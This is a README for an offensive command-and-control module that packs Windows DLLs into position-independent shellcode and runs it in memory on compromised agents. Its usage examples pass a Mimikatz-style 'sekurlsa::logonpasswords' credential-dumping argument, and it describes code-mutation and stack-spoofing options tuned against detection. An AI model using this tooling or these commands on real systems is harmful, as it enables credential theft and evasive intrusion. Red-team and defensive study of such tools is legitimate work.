# Crystal Kit (emp3r0r module)

Crystal-Kit is a Crystal Palace integration for emp3r0r, replicating the Sliver
port [`licitrasimone/crystal-kit-sliver`](https://github.com/licitrasimone/crystal-kit-sliver).

It provides two modules:

| Module | Type | Purpose |
|--------|------|---------|
| `crystal_pack` | local (C2) | Convert a Windows DLL into Crystal Palace PICO shellcode |
| `crystal_kit`  | agent (`dll`) | Run a PICO blob in memory on the agent, then unload |

The Windows C agent also builds a Crystal Palace PICO directly with `generate_c --type windows_gnu --format pico`; `crystal_kit` loads that container without going through `crystal_pack` or `postex-loader`.

Crystal Palace links a Windows PE/DLL into a position-independent code (PICO)
blob using the bundled `postex-loader` spec, which resolves APIs at runtime via
ror13 hashes — **no `--gmh`/`--gpa` addresses are required**.

## Usage

### 1. Convert a DLL into PICO (`crystal_pack`, C2-side)

```text
crystal_pack --dll /path/to/postex.dll
crystal_pack --dll /path/to/postex.dll --output /path/to/postex.pico.bin
crystal_pack --dll /path/to/postex.dll --args "sekurlsa::logonpasswords exit"
crystal_pack --dll /path/to/postex.dll --link-options "+optimize +disco +shatter +regdance"
```

- `--dll` is the local PE/DLL to wrap.
- `--args` is baked into the PICO at link time and delivered to the DLL's `DllMain` via `lpReserved` when no runtime args are supplied.
- `--link-options` applies Crystal Palace BTF transforms to both PICOs before export. The accepted values are `+optimize`, `+disco`, `+gofirst`, `+mutate`, `+shatter`, `+blockparty`, `+regdance`, `+relax`, and `+unwind`. `+optimize` removes unreferenced functions, `+gofirst` keeps `go()` first, `+disco` randomizes function order, `+blockparty` randomizes basic blocks within functions, `+shatter` randomizes basic blocks program wide, `+regdance` randomizes non-volatile registers, and `+mutate` rewrites instructions with constants from a fixed seed. `+unwind` and `+shatter` are incompatible. Leave the flag unset to use the spec's own options.

### 2. Run a PICO on the agent (`crystal_kit`, agent-side)

```text
crystal_kit --file /path/on/agent/to/payload.pico.bin
crystal_kit --file memfs:///payload.pico.bin
crystal_kit --file memfs:///payload.pico.bin --args "sekurlsa::logonpasswords exit"
```

- `--file` is the Crystal Palace PICO `.bin` on the agent (local path or
  `memfs:///...`).
- `--args` is an optional runtime string delivered to the PICO entry and then
  to the post-ex DLL's `DllMain` (`lpReserved` on `DLL_PROCESS_ATTACH`) as
  `<write_handle_hex>|<args>`. The packed DLL can stream stdout/stderr to that
  inherited pipe handle; the loader drains it and returns the output to the
  operator through the module's callback, so it reaches the C2 terminal.
  Runtime args override baked args. When `--args` is omitted, baked args are
  passed as-is.

The `crystal_kit` loader DLL (`CrystalKit.x64.dll`) exports the COFFLoader-style
`LoadAndRun(char *argsBuffer, uint32_t bufferSize, goCallback callback)` and is
loaded in memory by the agent, then unloaded after the job is done.

```c
int __cdecl LoadAndRun(char *argsBuffer, uint32_t bufferSize, goCallback callback);
```

The wrapper accepts both a Crystal Palace container (`crystal_pack` or the C agent's direct `format=pico`) and a raw postex-loader PIC. For a container it validates the directive stream, allocates a page-aligned code region and a read-write data region with `PAGE_READWRITE`, applies copy, import, and relocation directives into both the code and data regions, flips only the code pages to `PAGE_EXECUTE_READ` with `VirtualProtect` while leaving the data region writable, flushes the instruction cache, and jumps to the header's entrypoint. No `PAGE_EXECUTE_READWRITE` mapping is ever held. When runtime args are supplied, the wrapper also creates an anonymous pipe and hands the packed DLL the write handle, then drains the read end and forwards the output through the callback so it appears in the C2 terminal.

## Build

```bash
bash make_all.sh
```

- `x86_64-w64-mingw32-gcc` for `CrystalKit.x64.dll` and the postex-loader
  objects.
- `nasm` for the SilentMoonwalk stack-spoofing stub.
- Java for the `crystal_pack` link step.
- Crystal Palace: the `emp3r0r-builder` image downloads the pinned `https://tradecraftgarden.org/download/cpdist<version>.tgz` archive, verifies its pinned SHA-256, and caches it at `/opt/crystalpalace`; `core/build.py` copies it into the gitignored `crystalpalace/` directory before the module build runs.

## Notes

- x64 only (upstream Crystal-Kit constraint).
- The `crystal_kit` loader DLL is unloaded by the agent after `LoadAndRun`
  returns; the PICO region itself is freed after the entrypoint returns.
- Native crashes inside the PICO are contained by the same Vectored Exception
  Handler used by the COFFLoader DLL path (`RunWindowsCOFFViaDLL`); a fault is
  converted into an operator-visible error instead of killing the agent.
- `crystal_pack` rebuilds `postex-loader/src` into `postex-loader/bin` on every
  run, so edits to that loader reach the PICO. It uses
  `x86_64-w64-mingw32-gcc` when present and Zig's `x86_64-windows-gnu` target
  otherwise, and needs `nasm` for the stack-spoofing stub.

## Detection loop contract

- `crystal_pack` takes a `windows_dll` agent. Never wrap a `windows_executable` agent or use donut as a substitute when the loop's producer is `crystal_pack`.
- The generated PICO is the `postex-loader` linked by `postex-loader/loader.spec`. The spec binds `_DLL_`, `_MASK_`, `_PICO_`, and `_DLLARGS_` by name; those markers, the section names, and `build.sh`'s toolchain are the artifact contract. Do not rename them, remove the nested PICO, or make `_PICO_` optional.
- Crystal Palace is the linker, and its build options are a tuning surface. `--link-options` (or `link_options` in `config.json`) applies BTF transforms to both PICOs; the spec may also change its `make pic`/`make object` options and use linker verbs such as `ised`, `rule`, `dfr`, `mask`, `encode`, `prepend`, `strip`, `linkpost`, `attach`, `preserve`, and `optout`. Change these instead of the Makefile.
- `common.mk` and the `Makefile` compile flags are correctness fixes. `-mno-sse2` keeps an aligned SSE2 constant load from faulting after Crystal Palace concatenates sections without preserving 16-byte `.rdata` alignment; `-fno-jump-tables`, `-fno-builtin`, `-fno-sanitize`, and `-fno-stack-protector` keep references Crystal Palace cannot relocate out of the objects. Do not change them for evasion.
- `build.sh` rebuilds the postex-loader objects on every link with the module toolchain (the `x86_64-w64-mingw32-gcc` shim, i.e. Zig clang) and `-mno-sse2`. Keep that toolchain selection.
- Diagnose execution bottom-up: (1) `loader_windows` reaches the PICO and calls it; (2) the PICO maps the masked DLL, resolves imports, runs TLS callbacks, and calls the DLL entry and exported `main`; (3) the agent's expected UUID checks in. A loader that exits before calling the PICO is a loader bug, not a producer bug.
- The active PICO that checked in is the known-good reference. A fresh PICO from a new agent DLL differs by a few bytes because the UUID/config size changed; byte inequality is not a failure.
- Before the first edit to `postex-loader` or `build.sh`, read `README.md` and `postex-loader/loader.spec`. The knowledge cache explains Crystal Palace as a technique; the spec is authoritative for this module's resource contract.

## Testing

```bash
# Build the DLL module payload + postex-loader objects
bash make_all.sh

# Build the benign PICO fixtures (needs mingw + java + crystalpalace.jar)
bash generate-test-pico.sh

# Run the module tests (Windows amd64)
cd ../.. && go test ./internal/cc/modules -run TestCrystalKit -v
```

`TestCrystalKitPackAndRunWorkflow` additionally compiles
`testdata/cmdexec.c`, packs it into PICO via `crystal_pack`, runs it through
`crystal_kit` with `--args "ipconfig /all"`, and asserts the command output.
It requires `bash` and `java` on `PATH`.

## Attribution

This port follows the cross-C2 pattern of
[`Crystal-Kit-Xenon`](https://github.com/nickswink/Crystal-Kit-Xenon) and the
Sliver port [`crystal-kit-sliver`](https://github.com/licitrasimone/crystal-kit-sliver).

- **rasta-mouse** — [Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit) (MIT)
- **nickswink** — [Crystal-Kit-Xenon](https://github.com/nickswink/Crystal-Kit-Xenon) (MIT)
- **Simone Licitra (`licitrasimone`)** — [crystal-kit-sliver](https://github.com/licitrasimone/crystal-kit-sliver) (MIT)
- **Raphael Mudge / AFF-WG** — [Crystal Palace](https://tradecraftgarden.org/) (BSD-3-Clause)
- **TrustedSec** — [COFFLoader](https://github.com/TrustedSec/COFFLoader) (BSD-3-Clause)
